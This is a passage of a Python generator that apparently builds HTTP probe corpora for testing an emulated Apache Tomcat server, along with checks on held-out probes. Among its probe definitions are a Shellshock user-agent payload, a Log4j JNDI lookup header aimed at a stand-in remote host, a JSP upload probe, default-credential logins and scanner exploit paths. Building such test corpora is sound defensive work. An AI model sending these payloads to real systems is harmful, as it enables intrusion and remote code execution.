          host="198.51.100.23"),
        H("favicon-ims-future", "If-Modified-Since in the future", "GET", "/favicon.ico", "close",
          headers=["If-Modified-Since: Fri, 01 Jan 2100 00:00:00 GMT"]),
        H("tomcat-svg-range", "A range of the logo", "GET", "/tomcat.svg", "keep-alive", headers=["Range: bytes=100-200"]),
        H("docs-release-notes-head", "HEAD of a documentation file", "HEAD", "/docs/RELEASE-NOTES.txt", None),
        H("examples-session", "An example servlet", "GET", "/examples/servlets/servlet/SessionExample", "close"),
        H("host-manager-auth", "The host manager's text interface with a password", "GET",
          "/host-manager/text/list", "keep-alive", headers=[basic("tomcat", "tomcat")]),
        H("login-admin-password", "Failed portal login as admin with a common password", "POST",
          "/portal/j_security_check", None, headers=[FORM], body=login_body("admin", "123456")),
        H("login-http10", "Failed portal login over HTTP/1.0", "POST", "/portal/j_security_check", "close",
          version="HTTP/1.0", headers=[FORM], body=login_body("sales", "Summer2023")),
        H("cve-put-jsp-space", "PUT of a JSP with a trailing encoded space", "PUT", "/probe.jsp%20", None,
          headers=["Content-Type: application/octet-stream"], body="<% out.print(1); %>"),
        H("options-portal-js", "OPTIONS of a portal script", "OPTIONS", "/portal/js/site.js", None),
        H("delete-portal-page", "DELETE of a portal page", "DELETE", "/portal/about.html", "keep-alive"),
        H("post-tomcat-css", "POST to a file of the welcome page", "POST", "/tomcat.css", None, headers=[FORM], body="x=1"),
        H("upgrade-h2c", "An upgrade to HTTP/2 in clear", "GET", "/", "Upgrade, HTTP2-Settings",
          headers=["Upgrade: h2c", "HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA"]),
        H("websocket-upgrade", "A WebSocket upgrade of the welcome page", "GET", "/", "Upgrade",
          headers=["Upgrade: websocket", "Sec-WebSocket-Version: 13", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ=="]),
        H("shellshock-root", "A header that attacks CGI shells", "GET", "/cgi-bin/test-cgi", "close",
          ua="() { :; }; echo; /bin/id"),
        H("log4j-root", "A header that attacks a logging library", "GET", "/", None,
          headers=["X-Api-Version: ${jndi:ldap://198.51.100.9/a}"]),
    ]
    # Paths of other products, each in another form.
    paths = [
        "/invoker/JMXInvokerServlet", "/jmx-console/", "/web-console/", "/struts2-showcase/", "/axis2/axis2-admin/",
        "/console/login/LoginForm.jsp", "/owa/auth/logon.aspx", "/solr/admin/cores", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/tomcat/manager/html", "/manager/deploy", "/shell.war",
    ]
    forms = [("GET", None), ("GET", "close"), ("GET", "keep-alive"), ("HEAD", "close")]
    for i, path in enumerate(paths):
        method, conn = forms[i % len(forms)]
        P.append(H(f"missing-{slug(path)}", f"{method} of the missing path {path}", method, path, conn))
    return P


def holdout_tls() -> list:
    P = [
        H("tls-manager-auth", "Wrong password over TLS", "GET", "/manager/html", "keep-alive",
          headers=[basic("admin", "letmein")]),
        H("tls-protected-http10", "A protected page over TLS, HTTP/1.0", "GET", "/portal/account/orders.jsp", None,
          version="HTTP/1.0"),
        H("tls-root-query", "A query on the welcome page over TLS", "GET", "/?page=1", "close"),
        H("tls-login-password", "A failed login over TLS with a common password", "POST", "/portal/j_security_check",
          "close", headers=[FORM], body=login_body("webmaster", "password1")),
        H("tls-api-head", "HEAD of the status API over TLS", "HEAD", "/portal/api/status", None),
        H("tls-missing", "A missing page over TLS", "GET", "/wp-content/debug.log", "close"),
    ]
    for p in P:
        p.update(TLS)
    return P


def sets(nmap: list | None = None):
    return {
        "tomcat": compiled_files(nmap),
        "tomcat-holdout": {"requests.yaml": ("Requests no compiled set sends", PLAIN, holdout()),
                           "https.yaml": ("Requests no compiled set sends, over TLS", TLS, holdout_tls())},
    }


# ---------------------------------------------------------------- generation

#: Request headers no server decides a status, a body or the connection on
#: (rsh_lab::corpus::essence).
UNDECIDING = {"accept", "accept-language", "cookie", "referer", "user-agent", "x-forwarded-for"}


def essence_of(data: str) -> str:
    head, sep, body = data.partition("\r\n\r\n")
    if not sep:
        return data
    lines = [l.rstrip("\r") for l in head.split("\n")]
    if not lines[0].rsplit(" ", 1)[-1].startswith("HTTP/"):
        return data
    headers = []
    for line in lines[1:]:
        if ":" not in line:
            headers.append(line)
            continue
        name, _, value = line.partition(":")
        name = name.lower()
        if name in UNDECIDING:
            continue
        value = value.strip()
        if name in ("connection", "expect"):
            value = value.lower()
        if name == "host":
            value = value.lower()
            for port in (":80", ":443"):
                if value.endswith(port):
                    value = value[: -len(port)]
            if value in ("{{target.host}}", "www.northwind-trading.example", "portal.kestrel.test"):
                value = "{host}"
        headers.append(f"{name}:{value}")
    return "\n".join([lines[0], *sorted(headers)]) + "\n\n" + body


def essence(p: dict, default_transport: str) -> tuple:
    steps = []
    for kind, value in p["steps"]:
        if kind == "send":
            steps.append(essence_of(value))
        elif kind == "send_hex":
            steps.append(essence_of(value.decode("latin-1")))
        elif kind in ("starttls", "shutdown"):
            steps.append(kind)
    return (p.get("transport", default_transport), tuple(steps))


def repeats(files_by_set: dict) -> list:
    compiled = {}
    for _, (_, defaults, probes) in ((n, v[:3]) for n, v in files_by_set["tomcat"].items()):
        for p in probes:
            compiled.setdefault(essence(p, defaults.get("transport", "tcp")), p["id"])
    out = []
    for name, spec in files_by_set["tomcat-holdout"].items():
        _, defaults, probes = spec[:3]
        for p in probes:
            twin = compiled.get(essence(p, defaults.get("transport", "tcp")))
            if twin:
                out.append(f"tomcat-holdout/{p['id']} asks what tomcat/{twin} asks")
    return out


DOCS = {
    "tomcat": "Apache Tomcat: the default web applications and a portal application, the manager's Basic "
              "authentication, the portal's form login, scanner paths, malformed requests, HTTP and HTTPS.",
    "tomcat-holdout": "Held out: requests no compiled set sends. Only the gate replays them.",
}


def listed_probes(path: str) -> list:
    """The probes of a generated file as far as README.md lists them (id, description, tags)."""
    with open(path, encoding="utf-8") as f:
        blocks = re.split(r"(?m)^  - id: ", f.read())[1:]
    out = []
    for block in blocks:
        fields = dict(re.findall(r"(?m)^    (description|tags): (.*)$", block))
        out.append({"id": block.split("\n", 1)[0].strip(), "description": json.loads(fields["description"]),
                    "tags": json.loads(fields["tags"]), "steps": []})
    return out


def main(argv: list) -> int:
    import importlib.util

    check = "--check" in argv
    tools = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    spec = importlib.util.spec_from_file_location("gen_corpus", os.path.join(tools, "gen-corpus.py"))
    gen = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(gen)
    gen.SET_DOC.update(DOCS)
    gen.FORMAT2_SETS = gen.FORMAT2_SETS | {"tomcat"}
    gen.HELD_OUT = {**gen.HELD_OUT, "tomcat-holdout": ("tomcat",)}

    nmap, unchecked = None, []
    title = f"nmap {gen.NMAP_IMAGE.split('@')[0]} service probes a web port is sent (TCP)"
    try:
        nmap_file = gen.ensure_nmap_file()
        rev = gen.nmap_revision(nmap_file)
        probes = [p for p in gen.nmap_set(nmap_file)
                  if p["description"].split("nmap -sV probe ")[1].split(" ")[0] in NMAP_NAMES]
        nmap = (title, PLAIN, probes, rev)
    except (OSError, SystemExit, Exception) as err:  # no Docker: keep what is there
        kept = os.path.join(gen.CORPUS, "tomcat", "nmap.yaml")
        if os.path.exists(kept):
            # README.md still lists the file that stays; its content cannot be compared.
            nmap = (title, PLAIN, listed_probes(kept), None)
            unchecked.append("tomcat/nmap.yaml")
        print(f"nmap probes not generated: {err}", file=sys.stderr)

    all_sets = sets(nmap)
    again = repeats(all_sets)
    if again:
        print("held-out probes must send what no compiled probe sends:\n  " + "\n  ".join(again), file=sys.stderr)
        return 2
    gaps = surface_gaps(all_sets["tomcat"])
    if gaps:
        print("the two ports are not asked alike:\n  " + "\n  ".join(gaps), file=sys.stderr)
        return 2
    gaps = order_gaps(all_sets["tomcat"])
    if gaps:
        print("the TLS probes would be compiled wrongly:\n  " + "\n  ".join(gaps), file=sys.stderr)
        return 2
    changed = []
    for set_name, files in all_sets.items():
        ids = [p["id"] for s in files.values() for p in s[2]]
        dup = sorted({i for i in ids if ids.count(i) > 1})
        if dup:
            print(f"{set_name}: duplicate probe ids {dup}", file=sys.stderr)
            return 2
        want = {name: gen.render(set_name, name, s) for name, s in files.items()
                if f"{set_name}/{name}" not in unchecked}
        want["README.md"] = gen.readme(set_name, files) + "\n"
        target = os.path.join(gen.CORPUS, set_name)
        os.makedirs(target, exist_ok=True)
        for name, text in want.items():
            path = os.path.join(target, name)
            old = None
            if os.path.exists(path):
                with open(path, encoding="utf-8") as f:
                    old = f.read()
            if old != text:
                changed.append(path)
                if not check:
                    with open(path, "w", encoding="utf-8") as f:
                        f.write(text)
        print(f"{set_name}: {len(ids)} probes")
    for name in unchecked:
        print(f"{name}: not checked" if check else f"{name}: left as it is")
    print(f"{len(changed)} files " + ("would change" if check else "written"))
    wrong = []
    if check:
        root = os.path.dirname(os.path.dirname(gen.CORPUS))
        for bundle in sorted(glob.glob(os.path.join(root, "profiles", "tomcat", "*", "bundle"))):
            try:
                gaps = bundle_gaps(bundle)
            except ImportError:
                print(f"SKIPPED the check of {os.path.relpath(bundle, root)}: PyYAML is not installed")
                continue
            wrong += gaps
            print(f"{os.path.relpath(bundle, root)}: {len(gaps)} defects")
        if wrong:
            print("the compiled profile answers wrongly:\n  " + "\n  ".join(wrong), file=sys.stderr)
    return 1 if check and (changed or wrong) else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
